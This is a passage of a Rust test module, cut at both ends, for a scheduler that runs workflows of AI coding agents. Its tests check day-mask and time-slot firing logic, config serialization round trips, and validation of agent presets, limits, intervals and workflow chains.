            DayMask::EVERY_DAY,
            DayMask(0x7f),
            DayMask(0xff),
            DayMask(0x80),
        ] {
            assert!(mask.is_every_day(), "{mask:?}");
            assert!((0..=6).all(|day| mask.allows(day)), "{mask:?}");
            assert!(mask.allows(7), "{mask:?}");
        }
        assert_eq!(DayMask::default(), DayMask::EVERY_DAY);
    }

    #[test]
    fn day_mask_weekdays() {
        let weekdays = DayMask::WEEKDAYS;
        assert!(!weekdays.is_every_day());
        assert!((0..=4).all(|day| weekdays.allows(day)));
        assert!(!weekdays.allows(5) && !weekdays.allows(6) && !weekdays.allows(7));
    }

    #[test]
    fn day_mask_with_round_trips() {
        let mask = DayMask::WEEKDAYS.with(2, false);
        assert!(!mask.allows(2) && mask.allows(1) && mask.allows(3));
        assert_eq!(mask.with(2, true), DayMask::WEEKDAYS);
        assert!(DayMask::WEEKDAYS.with(5, true).allows(5));
        // Turning on the rest makes every day.
        assert!(DayMask::WEEKDAYS.with(5, true).with(6, true).is_every_day());
        // Setting a day on an empty mask leaves just that day.
        let monday = DayMask::EVERY_DAY.with(0, true);
        assert!(monday.allows(0) && !monday.allows(1));
        // Turning off the only day leaves the empty mask, which is every day.
        assert!(monday.with(0, false).is_every_day());
        // Out of range changes nothing.
        assert_eq!(DayMask::WEEKDAYS.with(7, true), DayMask::WEEKDAYS);
        assert_eq!(DayMask::WEEKDAYS.with(200, false), DayMask::WEEKDAYS);
    }

    #[test]
    fn time_of_day_seconds_and_validity() {
        assert_eq!(time(0, 0).seconds(), 0);
        assert_eq!(time(9, 30).seconds(), 9 * 3600 + 30 * 60);
        assert_eq!(time(23, 59).seconds(), 86_340);
        assert!(time(0, 0).is_valid() && time(23, 59).is_valid());
        assert!(!time(24, 0).is_valid() && !time(9, 60).is_valid());
        assert!(time(9, 59) < time(10, 0));
    }

    // --- is_due ---

    #[test]
    fn interval_due_only_after_armed_interval() {
        let schedule = every_minutes(30);
        let armed = unix(0, 10, 0);
        assert!(!schedule.is_due(None, clock(0, 12, 0)));
        assert!(!schedule.is_due(Some(armed), clock(0, 10, 29)));
        assert!(schedule.is_due(Some(armed), clock(0, 10, 30)));
        assert!(schedule.is_due(Some(armed), clock(0, 15, 0)));
        // An anchor in the future (a clock that went back) is not due.
        assert!(!schedule.is_due(Some(unix(0, 12, 0)), clock(0, 10, 0)));
    }

    #[test]
    fn unarmed_is_never_due() {
        for schedule in [
            every_minutes(5),
            every_hours(1),
            at(&[(0, 0)]),
            WorkflowSchedule::default(),
        ] {
            assert!(!schedule.is_due(None, clock(3, 12, 0)));
            assert_eq!(schedule.next_fire(None, clock(3, 12, 0)), None);
        }
    }

    #[test]
    fn zero_interval_is_never_due() {
        for schedule in [every_minutes(0), every_hours(0)] {
            assert!(!schedule.is_due(Some(0), clock(3, 12, 0)));
            assert!(!schedule.is_due(Some(FRIDAY), clock(0, 0, 0)));
        }
    }

    #[test]
    fn hours_interval() {
        let schedule = every_hours(2);
        let armed = unix(0, 8, 0);
        assert!(!schedule.is_due(Some(armed), clock(0, 9, 59)));
        assert!(schedule.is_due(Some(armed), clock(0, 10, 0)));
    }

    #[test]
    fn manual_is_never_due() {
        let schedule = WorkflowSchedule::default();
        assert_eq!(schedule.trigger, Trigger::Manual);
        assert!(!schedule.is_due(Some(0), clock(5, 12, 0)));
        assert!(!schedule.is_due(Some(FRIDAY), clock(0, 0, 0)));
    }

    #[test]
    fn at_fires_once_per_slot() {
        let schedule = at(&[(9, 0)]);
        let armed = unix(0, 8, 0);
        assert!(!schedule.is_due(Some(armed), clock(0, 8, 59)));
        assert!(schedule.is_due(Some(armed), clock(0, 9, 0)));
        assert!(schedule.is_due(Some(armed), clock(0, 14, 0)));
        // Fired at the slot: not again the same slot, due again the next day.
        let fired = unix(0, 9, 0);
        assert!(!schedule.is_due(Some(fired), clock(0, 9, 0)));
        assert!(!schedule.is_due(Some(fired), clock(0, 23, 59)));
        assert!(!schedule.is_due(Some(fired), clock(1, 8, 59)));
        assert!(schedule.is_due(Some(fired), clock(1, 9, 0)));
    }

    #[test]
    fn several_missed_slots_fire_once() {
        let schedule = at(&[(9, 0), (12, 0), (15, 0)]);
        let armed = unix(0, 8, 0);
        // Asleep through 09:00 and 12:00: one fire at 16:00 ...
        assert!(schedule.is_due(Some(armed), clock(0, 16, 0)));
        // ... and then nothing until the next slot.
        let fired = unix(0, 16, 0);
        assert!(!schedule.is_due(Some(fired), clock(0, 16, 30)));
        assert!(!schedule.is_due(Some(fired), clock(0, 23, 59)));
        assert!(!schedule.is_due(Some(fired), clock(1, 8, 59)));
        assert!(schedule.is_due(Some(fired), clock(1, 9, 0)));
        // Missing whole days is one fire as well.
        assert!(schedule.is_due(Some(armed), clock(3, 10, 0)));
    }

    #[test]
    fn a_slot_earlier_than_the_anchor_does_not_fire() {
        let schedule = at(&[(9, 0)]);
        // Armed at 10:00 after today's 09:00: waits for tomorrow.
        let armed = unix(0, 10, 0);
        assert!(!schedule.is_due(Some(armed), clock(0, 10, 0)));
        assert!(!schedule.is_due(Some(armed), clock(0, 22, 0)));
        assert!(schedule.is_due(Some(armed), clock(1, 9, 0)));
    }

    #[test]
    fn a_later_slot_the_same_day_fires() {
        let schedule = at(&[(9, 0), (17, 0)]);
        let armed = unix(0, 10, 0);
        assert!(!schedule.is_due(Some(armed), clock(0, 16, 59)));
        assert!(schedule.is_due(Some(armed), clock(0, 17, 0)));
    }

    #[test]
    fn an_invalid_time_is_ignored() {
        let armed = unix(0, 8, 0);
        // 09:60 would read as 10:00 if it counted.
        let only_bad = at(&[(9, 60), (24, 0), (30, 0)]);
        assert!(!only_bad.is_due(Some(armed), clock(0, 10, 30)));
        assert!(!only_bad.is_due(Some(armed), clock(0, 23, 59)));
        let mixed = at(&[(9, 60), (9, 0)]);
        assert!(!mixed.is_due(Some(armed), clock(0, 8, 59)));
        assert!(mixed.is_due(Some(armed), clock(0, 9, 0)));
        // After firing at 09:00 the bad 10:00 does not fire again.
        assert!(!mixed.is_due(Some(unix(0, 9, 0)), clock(0, 10, 30)));
    }

    #[test]
    fn the_day_mask_gates_intervals() {
        // Friday is weekday 4.
        let armed = unix(0, 0, 0);
        let mut schedule = every_hours(1);
        schedule.days = DayMask(0b0000_1111); // Monday to Thursday
        assert!(!schedule.is_due(Some(armed), clock(0, 12, 0)));
        // Saturday, Sunday, then Monday, which is allowed.
        assert!(!schedule.is_due(Some(armed), clock(1, 12, 0)));
        assert!(!schedule.is_due(Some(armed), clock(2, 12, 0)));
        assert!(schedule.is_due(Some(armed), clock(3, 12, 0)));
        schedule.days = DayMask(0b0001_0000); // Friday only
        assert!(schedule.is_due(Some(armed), clock(0, 12, 0)));
        assert!(!schedule.is_due(Some(armed), clock(1, 12, 0)));
    }

    #[test]
    fn the_day_mask_gates_times() {
        let mut schedule = at(&[(9, 0)]);
        let armed = unix(0, 0, 0);
        schedule.days = DayMask::WEEKDAYS;
        assert!(schedule.is_due(Some(armed), clock(0, 9, 0))); // Friday
        // The weekend blocks it, even though the slot was missed.
        assert!(!schedule.is_due(Some(unix(0, 9, 0)), clock(1, 9, 0)));
        assert!(!schedule.is_due(Some(unix(0, 9, 0)), clock(2, 12, 0)));
        assert!(schedule.is_due(Some(unix(0, 9, 0)), clock(3, 9, 0))); // Monday
        schedule.days = DayMask(0b0000_1111); // Monday to Thursday
        assert!(!schedule.is_due(Some(armed), clock(0, 9, 0)));
    }

    // --- next_fire ---

    #[test]
    fn next_fire_is_none_for_manual_and_unarmed() {
        assert_eq!(
            WorkflowSchedule::default().next_fire(Some(0), clock(0, 12, 0)),
            None
        );
        assert_eq!(every_hours(1).next_fire(None, clock(0, 12, 0)), None);
        assert_eq!(at(&[(9, 0)]).next_fire(None, clock(0, 12, 0)), None);
    }

    #[test]
    fn next_fire_is_none_for_nothing_to_wait_for() {
        let now = clock(0, 12, 0);
        assert_eq!(every_minutes(0).next_fire(Some(0), now), None);
        assert_eq!(every_hours(0).next_fire(Some(0), now), None);
        assert_eq!(at(&[]).next_fire(Some(0), now), None);
        assert_eq!(at(&[(9, 60), (24, 0)]).next_fire(Some(0), now), None);
    }

    #[test]
    fn next_fire_is_now_when_due() {
        let now = clock(0, 12, 0);
        assert_eq!(
            every_hours(1).next_fire(Some(unix(0, 10, 0)), now),
            Some(now.now)
        );
        assert_eq!(
            at(&[(9, 0)]).next_fire(Some(unix(0, 8, 0)), now),
            Some(now.now)
        );
    }

    #[test]
    fn next_fire_of_an_interval_is_anchor_plus_interval() {
        let anchor = unix(0, 10, 0);
        let now = clock(0, 10, 10);
        assert_fires_at(&every_minutes(30), Some(anchor), now, unix(0, 10, 30));
        assert_fires_at(&every_hours(3), Some(anchor), now, unix(0, 13, 0));
        // Across midnight.
        assert_fires_at(&every_hours(20), Some(anchor), now, unix(1, 6, 0));
    }

    #[test]
    fn next_fire_of_an_interval_skips_disallowed_days() {
        // Weekdays only. Friday 22:00 plus four hours is Saturday 02:00, so it
        // waits for Monday's first second.
        let mut schedule = every_hours(4);
        schedule.days = DayMask::WEEKDAYS;
        let anchor = unix(0, 22, 0);
        assert_fires_at(&schedule, Some(anchor), clock(0, 22, 30), unix(3, 0, 0));
        // The interval ended on a disallowed day: waits for Monday as well.
        assert_fires_at(&schedule, Some(anchor), clock(1, 10, 0), unix(3, 0, 0));
        assert_fires_at(&schedule, Some(anchor), clock(2, 23, 59), unix(3, 0, 0));
        // An interval landing on an allowed day is not moved.
        assert_fires_at(
            &schedule,
            Some(unix(0, 10, 0)),
            clock(0, 10, 5),
            unix(0, 14, 0),
        );
        // An interval spanning several days lands where it lands, if allowed.
        let mut long = every_hours(72);
        long.days = DayMask::WEEKDAYS;
        assert_fires_at(&long, Some(unix(0, 9, 0)), clock(0, 9, 5), unix(3, 9, 0));
    }

    #[test]
    fn next_fire_of_times_picks_the_next_slot() {
        let schedule = at(&[(17, 0), (9, 0)]);
        let anchor = unix(0, 9, 0);
        // A later slot today.
        assert_fires_at(&schedule, Some(anchor), clock(0, 10, 0), unix(0, 17, 0));
        // Rolls over midnight to tomorrow's first slot.
        let fired = unix(0, 17, 0);
        assert_fires_at(&schedule, Some(fired), clock(0, 18, 0), unix(1, 9, 0));
        // Before the first slot of a day with nothing fired.
        assert_fires_at(&schedule, Some(fired), clock(1, 2, 0), unix(1, 9, 0));
        // An invalid time is not a slot.
        let mixed = at(&[(9, 60), (9, 0)]);
        assert_fires_at(&mixed, Some(unix(0, 9, 0)), clock(0, 10, 0), unix(1, 9, 0));
    }

    #[test]
    fn next_fire_of_times_skips_disallowed_days() {
        let mut schedule = at(&[(9, 0), (17, 0)]);
        schedule.days = DayMask::WEEKDAYS;
        // Friday evening, everything fired: Monday morning.
        let fired = unix(0, 17, 0);
        assert_fires_at(&schedule, Some(fired), clock(0, 18, 0), unix(3, 9, 0));
        // Saturday, and a missed slot does not fire on the weekend.
        assert_fires_at(&schedule, Some(fired), clock(1, 12, 0), unix(3, 9, 0));
        // Sunday late.
        assert_fires_at(&schedule, Some(fired), clock(2, 23, 0), unix(3, 9, 0));
        // A single allowed weekday looks a week ahead.
        schedule.days = DayMask(0b0001_0000); // Friday only
        assert_fires_at(&schedule, Some(fired), clock(0, 18, 0), unix(7, 9, 0));
    }

    #[test]
    fn next_fire_of_times_after_a_future_anchor_is_after_the_anchor() {
        // An anchor ahead of the clock: the next slot that can fire is after it.
        let schedule = at(&[(9, 0)]);
        let anchor = unix(1, 10, 0);
        assert_fires_at(&schedule, Some(anchor), clock(0, 12, 0), unix(2, 9, 0));
    }

    // --- serde ---

    fn full_workflow() -> Workflow {
        let mut workflow = Workflow::new("Nightly fixer", Uuid::new_v4());
        workflow.project_key = Some("example/repo".to_string());
        workflow.project_name = "repo".to_string();
        workflow.prompt = "Fix the flaky test.".to_string();
        workflow.author = StepAgent {
            preset_id: Some(Uuid::new_v4()),
            preset_name: Some("Claude".to_string()),
            model: Some("opus".to_string()),
            effort: Some("high".to_string()),
            auto_mode_presses: 2,
        };
        workflow.reviews = vec![
            ReviewStep {
                id: Uuid::new_v4(),
                name: "Codex review".to_string(),
                agent: StepAgent {
                    preset_id: Some(Uuid::new_v4()),
                    ..StepAgent::default()
                },
                prompt: "Review the diff.".to_string(),
            },
            ReviewStep {
                id: Uuid::new_v4(),
                name: "Second look".to_string(),
                agent: StepAgent {
                    preset_id: None,
                    preset_name: Some("Grok".to_string()),
                    ..StepAgent::default()
                },
                prompt: "Look again.".to_string(),
            },
        ];
        workflow.max_fix_rounds = 2;
        workflow.isolation = Isolation::InPlace;
        workflow.schedule = WorkflowSchedule {
            trigger: Trigger::At {
                times: vec![time(2, 30), time(14, 0)],
            },
            days: DayMask::WEEKDAYS,
        };
        workflow.only_when_changed = true;
        workflow.max_runs_per_day = 3;
        workflow.step_timeout_minutes = 90;
        workflow.on_pass = OnPass::DraftPr;
        workflow.task_on_changes = true;
        workflow.after = Some(ChainTrigger {
            workflow_id: Uuid::new_v4(),
            when: ChainWhen::Passed,
        });
        workflow.keep_panes = true;
        workflow.enabled = true;
        workflow
    }

    #[test]
    fn a_full_workflow_round_trips_through_json() {
        let workflow = full_workflow();
        let json = serde_json::to_string(&workflow).unwrap();
        let back: Workflow = serde_json::from_str(&json).unwrap();
        assert_eq!(back, workflow);
        // Names are the snake_case the config documents.
        let value: serde_json::Value = serde_json::from_str(&json).unwrap();
        assert_eq!(value["isolation"], "in_place");
        assert_eq!(value["on_pass"], "draft_pr");
        assert_eq!(value["schedule"]["trigger"]["kind"], "at");
        assert_eq!(value["schedule"]["days"], 0b0001_1111);
        assert_eq!(value["after"]["when"], "passed");
    }

    #[test]
    fn a_full_workflow_round_trips_through_settings_toml() {
        let workflow = full_workflow();
        let settings = Settings {
            workflows: vec![workflow.clone()],
            ..Settings::default()
        };
        let toml = toml::to_string(&settings).unwrap();
        let back: Settings = toml::from_str(&toml).unwrap();
        assert_eq!(back.workflows, vec![workflow]);
        // Every trigger kind survives it too.
        for trigger in [
            Trigger::Manual,
            Trigger::EveryMinutes { minutes: 45 },
            Trigger::EveryHours { hours: 6 },
            Trigger::At { times: Vec::new() },
        ] {
            let mut workflow = full_workflow();
            workflow.schedule.trigger = trigger;
            let settings = Settings {
                workflows: vec![workflow.clone()],
                ..Settings::default()
            };
            let back: Settings = toml::from_str(&toml::to_string(&settings).unwrap()).unwrap();
            assert_eq!(back.workflows, vec![workflow]);
        }
    }

    #[test]
    fn a_workflow_with_only_a_name_and_project_loads_safe() {
        let project_id = Uuid::new_v4();
        let json = format!(r#"{{"name":"Nightly","project_id":"{project_id}"}}"#);
        let workflow: Workflow = serde_json::from_str(&json).unwrap();
        assert_eq!(workflow.name, "Nightly");
        assert_eq!(workflow.project_id, project_id);
        assert!(!workflow.id.is_nil());
        assert!(!workflow.enabled);
        assert_eq!(workflow.schedule, WorkflowSchedule::default());
        assert_eq!(workflow.schedule.trigger, Trigger::Manual);
        assert!(workflow.schedule.days.is_every_day());
        assert_eq!(workflow.isolation, Isolation::Worktree);
        assert_eq!(workflow.on_pass, OnPass::Nothing);
        assert_eq!(workflow.step_timeout_minutes, DEFAULT_STEP_TIMEOUT_MINUTES);
        assert_eq!(workflow.step_timeout_minutes, 60);
        assert_eq!(workflow.author, StepAgent::default());
        assert!(workflow.reviews.is_empty());
        assert_eq!(workflow.max_fix_rounds, 0);
        assert_eq!(workflow.max_runs_per_day, 0);
        assert!(!workflow.only_when_changed && !workflow.task_on_changes && !workflow.keep_panes);
        assert!(workflow.after.is_none() && workflow.project_key.is_none());
        assert!(workflow.prompt.is_empty() && workflow.project_name.is_empty());
        // Even less loads: an empty object is a nameless, projectless workflow
        // that validation refuses.
        let empty: Workflow = serde_json::from_str("{}").unwrap();
        assert!(empty.name.is_empty() && empty.project_id.is_nil() && !empty.enabled);
        // Partial parts load too.
        let partial: Workflow = serde_json::from_str(
            r#"{"schedule":{"trigger":{"kind":"every_minutes"}},"after":{},
                "reviews":[{"prompt":"x"}],"author":{"auto_mode_presses":1}}"#,
        )
        .unwrap();
        assert_eq!(
            partial.schedule.trigger,
            Trigger::EveryMinutes { minutes: 0 }
        );
        assert_eq!(
            partial.after,
            Some(ChainTrigger {
                workflow_id: Uuid::nil(),
                when: ChainWhen::Finished
            })
        );
        assert_eq!(partial.reviews[0].agent, StepAgent::default());
        assert_eq!(partial.author.auto_mode_presses, 1);
        assert!(!partial.reviews[0].id.is_nil());
    }

    #[test]
    fn unset_options_are_not_written() {
        let workflow = Workflow::new("Bare", Uuid::new_v4());
        let value = serde_json::to_value(&workflow).unwrap();
        let object = value.as_object().unwrap();
        assert!(!object.contains_key("project_key"));
        assert!(!object.contains_key("after"));
        let author = object["author"].as_object().unwrap();
        for key in ["preset_name", "model", "effort"] {
            assert!(!author.contains_key(key), "{key}");
        }
        assert_eq!(object["enabled"], false);
    }

    #[test]
    fn new_workflow_is_off_with_defaults() {
        let project_id = Uuid::new_v4();
        let workflow = Workflow::new("Nightly", project_id);
        assert_eq!(workflow.name, "Nightly");
        assert_eq!(workflow.project_id, project_id);
        assert!(!workflow.id.is_nil());
        assert!(!workflow.enabled);
        assert_eq!(workflow.step_timeout_minutes, DEFAULT_STEP_TIMEOUT_MINUTES);
        assert_eq!(workflow.schedule.trigger, Trigger::Manual);
        assert_ne!(workflow.id, Workflow::new("Nightly", project_id).id);
    }

    #[test]
    fn loop_schedules_convert() {
        assert_eq!(
            WorkflowSchedule::from(LoopSchedule::EveryMinutes { minutes: 15 }),
            WorkflowSchedule {
                trigger: Trigger::EveryMinutes { minutes: 15 },
                days: DayMask::EVERY_DAY,
            }
        );
        assert_eq!(
            WorkflowSchedule::from(LoopSchedule::EveryHours { hours: 2 }),
            WorkflowSchedule {
                trigger: Trigger::EveryHours { hours: 2 },
                days: DayMask::EVERY_DAY,
            }
        );
        let daily = WorkflowSchedule::from(LoopSchedule::DailyAt {
            hour: 9,
            minute: 30,
        });
        assert_eq!(
            daily,
            WorkflowSchedule {
                trigger: Trigger::At {
                    times: vec![time(9, 30)]
                },
                days: DayMask::EVERY_DAY,
            }
        );
        assert!(daily.days.is_every_day());
    }

    // --- step_preset and validate ---

    struct Presets {
        all: Vec<AgentPreset>,
        claude: AgentPreset,
        codex: AgentPreset,
        grok: AgentPreset,
    }

    fn presets() -> Presets {
        let claude = AgentPreset::claude();
        let codex = AgentPreset::codex();
        let grok = AgentPreset::grok();
        Presets {
            all: vec![
                claude.clone(),
                codex.clone(),
                grok.clone(),
                AgentPreset::shell(),
                AgentPreset::browser(),
                AgentPreset::opencode(),
                AgentPreset::agy(),
            ],
            claude,
            codex,
            grok,
        }
    }

    fn agent(preset: &AgentPreset) -> StepAgent {
        StepAgent {
            preset_id: Some(preset.id),
            ..StepAgent::default()
        }
    }

    fn review(preset: &AgentPreset) -> ReviewStep {
        ReviewStep {
            id: Uuid::new_v4(),
            name: "Review".to_string(),
            agent: agent(preset),
            prompt: "Review the diff.".to_string(),
        }
    }

    /// A workflow with nothing wrong with it.
    fn valid(presets: &Presets) -> Workflow {
        let mut workflow = Workflow::new("Nightly", Uuid::new_v4());
        workflow.prompt = "Fix the flaky test.".to_string();
        workflow.author = agent(&presets.claude);
        workflow.reviews = vec![review(&presets.codex)];
        workflow.schedule = every_hours(2);
        workflow
    }

    fn problems(workflow: &Workflow, presets: &Presets) -> Vec<WorkflowProblem> {
        workflow.validate(&presets.all, std::slice::from_ref(workflow))
    }

    #[test]
    fn a_valid_workflow_has_no_problems() {
        let presets = presets();
        let workflow = valid(&presets);
        assert_eq!(problems(&workflow, &presets), vec![]);
        // Every limit is allowed right at its edge, and every trigger.
        let mut edge = valid(&presets);
        edge.max_fix_rounds = MAX_FIX_ROUNDS;
        edge.author.auto_mode_presses = MAX_AUTO_MODE_PRESSES;
        edge.reviews = (0..MAX_REVIEW_STEPS)
            .map(|_| review(&presets.grok))
            .collect();
        edge.on_pass = OnPass::DraftPr;
        edge.author.model = Some("opus".to_string());
        edge.author.effort = Some("high".to_string());
        for trigger in [
            Trigger::Manual,
            Trigger::EveryMinutes {
                minutes: MIN_INTERVAL_MINUTES,
            },
            Trigger::EveryHours { hours: 1 },
            Trigger::At {
                times: vec![time(0, 0), time(23, 59)],
            },
        ] {
            edge.schedule.trigger = trigger;
            assert_eq!(problems(&edge, &presets), vec![]);
        }
    }

    #[test]
    fn steps_are_the_author_then_the_reviews() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.reviews.push(review(&presets.grok));
        let steps: Vec<_> = workflow.steps().collect();
        assert_eq!(steps.len(), 3);
        assert_eq!(steps[0], (StepRef::Author, &workflow.author));
        assert_eq!(steps[1], (StepRef::Review(0), &workflow.reviews[0].agent));
        assert_eq!(steps[2], (StepRef::Review(1), &workflow.reviews[1].agent));
        let bare = Workflow::new("x", Uuid::new_v4());
        assert_eq!(bare.steps().count(), 1);
    }

    #[test]
    fn step_preset_resolves_or_says_why_not() {
        let presets = presets();
        let all = &presets.all;
        assert_eq!(
            step_preset(&agent(&presets.claude), all).map(|p| p.id),
            Ok(presets.claude.id)
        );
        assert_eq!(
            step_preset(&StepAgent::default(), all),
            Err(PresetProblem::Unset)
        );
        let missing = StepAgent {
            preset_id: Some(Uuid::new_v4()),
            ..StepAgent::default()
        };
        assert_eq!(step_preset(&missing, all), Err(PresetProblem::Missing));
        let by_kind =
            |preset: AgentPreset| step_preset(&agent(&preset), std::slice::from_ref(&preset)).err();
        assert_eq!(
            by_kind(AgentPreset::browser()),
            Some(PresetProblem::NotTerminal)
        );
        assert_eq!(
            by_kind(AgentPreset::shell()),
            Some(PresetProblem::NoProgram)
        );
        assert_eq!(
            by_kind(AgentPreset::opencode()),
            Some(PresetProblem::Unverified)
        );
        assert_eq!(by_kind(AgentPreset::amp()), Some(PresetProblem::Unverified));
        assert_eq!(
            by_kind(AgentPreset::gemini()),
            Some(PresetProblem::Unverified)
        );
        // The four verified agents are accepted.
        for preset in [
            AgentPreset::claude(),
            AgentPreset::codex(),
            AgentPreset::grok(),
            AgentPreset::agy(),
        ] {
            assert_eq!(by_kind(preset), None);
        }
    }

    #[test]
    fn validate_no_name() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.name = "  \t".to_string();
        assert_eq!(problems(&workflow, &presets), vec![WorkflowProblem::NoName]);
    }

    #[test]
    fn validate_no_project() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.project_id = Uuid::nil();
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::NoProject]
        );
    }

    #[test]
    fn validate_no_prompt() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.prompt = " \n ".to_string();
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::NoPrompt]
        );
    }

    #[test]
    fn validate_review_no_prompt() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.reviews.push(review(&presets.grok));
        workflow.reviews.push(review(&presets.grok));
        workflow.reviews[0].prompt = String::new();
        workflow.reviews[2].prompt = "  ".to_string();
        assert_eq!(
            problems(&workflow, &presets),
            vec![
                WorkflowProblem::ReviewNoPrompt(0),
                WorkflowProblem::ReviewNoPrompt(2)
            ]
        );
    }

    #[test]
    fn validate_too_many_reviews() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.reviews = (0..=MAX_REVIEW_STEPS)
            .map(|_| review(&presets.grok))
            .collect();
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::TooManyReviews]
        );
    }

    #[test]
    fn validate_preset_problems_name_the_step() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.author = StepAgent::default();
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::Preset {
                step: StepRef::Author,
                problem: PresetProblem::Unset
            }]
        );
        let cases = [
            (Some(Uuid::new_v4()), PresetProblem::Missing),
            (Some(presets.all[4].id), PresetProblem::NotTerminal),
            (Some(presets.all[3].id), PresetProblem::NoProgram),
            (Some(presets.all[5].id), PresetProblem::Unverified),
        ];
        for (preset_id, problem) in cases {
            let mut workflow = valid(&presets);
            workflow.reviews[0].agent.preset_id = preset_id;
            assert_eq!(
                problems(&workflow, &presets),
                vec![WorkflowProblem::Preset {
                    step: StepRef::Review(0),
                    problem
                }]
            );
        }
    }

    #[test]
    fn validate_override() {
        let presets = presets();
        // A value that can't be passed.
        let mut workflow = valid(&presets);
        workflow.author.model = Some("-x".to_string());
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::Override {
                step: StepRef::Author,
                error: OverrideError::BadValue(LaunchParam::Model)
            }]
        );
        // A preset with no flag for it: Grok has no effort flag.
        let mut workflow = valid(&presets);
        workflow.reviews[0] = review(&presets.grok);
        workflow.reviews[0].agent.effort = Some("high".to_string());
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::Override {
                step: StepRef::Review(0),
                error: OverrideError::NoFlag(LaunchParam::Effort)
            }]
        );
        // An unusable preset reports that, not the override too.
        let mut workflow = valid(&presets);
        workflow.author = StepAgent {
            model: Some("-x".to_string()),
            ..StepAgent::default()
        };
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::Preset {
                step: StepRef::Author,
                problem: PresetProblem::Unset
            }]
        );
    }

    #[test]
    fn validate_too_many_presses() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.author.auto_mode_presses = MAX_AUTO_MODE_PRESSES + 1;
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::TooManyPresses(StepRef::Author)]
        );
        let mut workflow = valid(&presets);
        workflow.reviews[0].agent.auto_mode_presses = u8::MAX;
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::TooManyPresses(StepRef::Review(0))]
        );
        // Also reported for a step whose preset is missing.
        let mut workflow = valid(&presets);
        workflow.author = StepAgent {
            auto_mode_presses: 10,
            ..StepAgent::default()
        };
        assert_eq!(
            problems(&workflow, &presets),
            vec![
                WorkflowProblem::Preset {
                    step: StepRef::Author,
                    problem: PresetProblem::Unset
                },
                WorkflowProblem::TooManyPresses(StepRef::Author)
            ]
        );
    }

    #[test]
    fn validate_too_many_fix_rounds() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.max_fix_rounds = MAX_FIX_ROUNDS + 1;
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::TooManyFixRounds]
        );
    }

    #[test]
    fn validate_no_times() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.schedule.trigger = Trigger::At { times: Vec::new() };
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::NoTimes]
        );
    }

    #[test]
    fn validate_bad_time() {
        let presets = presets();
        for bad in [time(24, 0), time(9, 60), time(255, 255)] {
            let mut workflow = valid(&presets);
            workflow.schedule.trigger = Trigger::At {
                times: vec![time(9, 0), bad],
            };
            assert_eq!(
                problems(&workflow, &presets),
                vec![WorkflowProblem::BadTime]
            );
        }
    }

    #[test]
    fn validate_interval_too_short() {
        let presets = presets();
        for trigger in [
            Trigger::EveryMinutes { minutes: 0 },
            Trigger::EveryMinutes {
                minutes: MIN_INTERVAL_MINUTES - 1,
            },
            Trigger::EveryHours { hours: 0 },
        ] {
            let mut workflow = valid(&presets);
            workflow.schedule.trigger = trigger;
            assert_eq!(
                problems(&workflow, &presets),
                vec![WorkflowProblem::IntervalTooShort]
            );
        }
        // An hour is long enough, and so is a huge count (no overflow).
        let mut workflow = valid(&presets);
        workflow.schedule.trigger = Trigger::EveryHours { hours: u32::MAX };
        assert_eq!(problems(&workflow, &presets), vec![]);
    }

    fn chained(workflow: &mut Workflow, to: Uuid) {
        workflow.after = Some(ChainTrigger {
            workflow_id: to,
            when: ChainWhen::Finished,
        });
    }

    #[test]
    fn validate_chain_self() {
        let presets = presets();
        let mut workflow = valid(&presets);
        let id = workflow.id;
        chained(&mut workflow, id);
        // Reported as itself only, not also as a cycle.
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::ChainSelf]
        );
    }

    #[test]
    fn validate_chain_missing() {
        let presets = presets();
        let mut workflow = valid(&presets);
        chained(&mut workflow, Uuid::new_v4());
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::ChainMissing]
        );
    }

    #[test]
    fn validate_chain_cycle() {
        let presets = presets();
        let mut a = valid(&presets);
        let mut b = valid(&presets);
        chained(&mut a, b.id);
        chained(&mut b, a.id);
        let all = vec![a.clone(), b.clone()];
        assert_eq!(
            a.validate(&presets.all, &all),
            vec![WorkflowProblem::ChainCycle]
        );
        assert_eq!(
            b.validate(&presets.all, &all),
            vec![WorkflowProblem::ChainCycle]
        );
        // A chain that is not a cycle is fine.
        let mut c = valid(&presets);
        chained(&mut b, c.id);
        chained(&mut a, b.id);
        c.after = None;
        let all = vec![a.clone(), b.clone(), c.clone()];
        for workflow in [&a, &b, &c] {
            assert_eq!(workflow.validate(&presets.all, &all), vec![]);
        }
    }

    #[test]
    fn validate_chain_cycle_reads_the_draft_not_its_saved_copy() {
        let presets = presets();
        let mut a = valid(&presets);
        let mut b = valid(&presets);
        chained(&mut b, a.id);
        // Saved: b follows a, and a follows nothing.
        let saved = vec![a.clone(), b.clone()];
        assert_eq!(a.validate(&presets.all, &saved), vec![]);
        // The draft of a now follows b, which the saved copy doesn't show.
        chained(&mut a, b.id);
        assert_eq!(
            a.validate(&presets.all, &saved),
            vec![WorkflowProblem::ChainCycle]
        );
        // And a draft that drops the link is fine though its saved copy has one.
        let saved = vec![a.clone(), b.clone()];
        a.after = None;
        assert_eq!(a.validate(&presets.all, &saved), vec![]);
    }

    #[test]
    fn validate_draft_pr_needs_worktree() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.on_pass = OnPass::DraftPr;
